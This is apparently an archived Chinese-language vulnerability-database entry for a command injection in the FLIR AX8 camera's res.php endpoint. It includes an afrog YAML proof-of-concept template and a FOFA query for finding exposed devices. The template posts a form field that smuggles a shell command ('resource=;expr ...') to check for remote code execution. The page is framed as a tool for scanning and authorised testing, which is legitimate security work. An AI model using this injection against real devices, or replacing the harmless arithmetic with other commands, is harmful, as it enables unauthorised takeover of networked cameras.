---
title: 'flix-ax8-command-injection: FLIR-AX8 res.php'
cve: ''
severity: 高危
type: ''
vendor: ''
product: flix-ax8
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flix-ax8-command-injection.yaml
biupoc_url: https://poc.biu.life/ti/nlNOeR_YfLEqYSi5Tb-vUKC4zURMy_UDqJUQPDKVzKPKPC1HfE-VBEGAB_2hDdAIhM9pSF9BA25MJZfdLyCEP4p7fs4
references:
- https://www.exploit-db.com/exploits/52240
- https://github.com/advisories/GHSA-f5cc-cq8v-8vmj
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://nvd.nist.gov/vuln/detail/CVE-2023-51126
- https://packetstormsecurity.com/files/169701/FLIR-AX8-1.46.16-Remote-Command-Injection.html
- https://cxsecurity.com/issue/WLB-2022080059
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://vuldb.com/vuln/206727
---

# flix-ax8-command-injection: FLIR-AX8 res.php

> 数据来源：[BiuPoC](https://poc.biu.life/ti/nlNOeR_YfLEqYSi5Tb-vUKC4zURMy_UDqJUQPDKVzKPKPC1HfE-VBEGAB_2hDdAIhM9pSF9BA25MJZfdLyCEP4p7fs4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：flix-ax8
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

FLIR-AX8 res.php 存在命令注入漏洞fofa: app="FLIR-FLIR-AX8"

## PoC

```yaml
id: flix-ax8-command-injection

info:
  name: FLIR-AX8 res.php
  author: icey_
  severity: high
  description: |
    FLIR-AX8 res.php 存在命令注入漏洞
    fofa: app="FLIR-FLIR-AX8"
  tags: flir,ax8,command-injection
  created: 2023/11/14

set:
  r1: randomInt(800000000, 1000000000)
  r2: randomInt(800000000, 1000000000)

rules:
  r0:
    request:
      method: POST
      path: /res.php
      headers:
        Content-Type: application/x-www-form-urlencoded
      body: |
        action=node&resource=;expr%20{{r1}}%20-%20{{r2}}
    expression: response.status == 200 && response.body.bcontains(bytes(string(r1 - r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_flix-ax8-command-injection-flir-ax8-res-php.yaml`](../../pocs/2025/2025_flix-ax8-command-injection-flir-ax8-res-php.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/flix-ax8-command-injection.yaml
- https://www.exploit-db.com/exploits/52240
- https://github.com/advisories/GHSA-f5cc-cq8v-8vmj
- https://nvd.nist.gov/vuln/detail/CVE-2022-37061
- https://www.rapid7.com/db/modules/exploit/linux/http/flir_ax8_unauth_rce_cve_2022_37061/
- https://neroteam.com/blog/flir-ax8-vulnerability-report
- https://nvd.nist.gov/vuln/detail/CVE-2023-51126
- https://packetstormsecurity.com/files/169701/FLIR-AX8-1.46.16-Remote-Command-Injection.html
- https://cxsecurity.com/issue/WLB-2022080059
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2022/CVE-2022-37061.yaml
- https://vuldb.com/vuln/206727
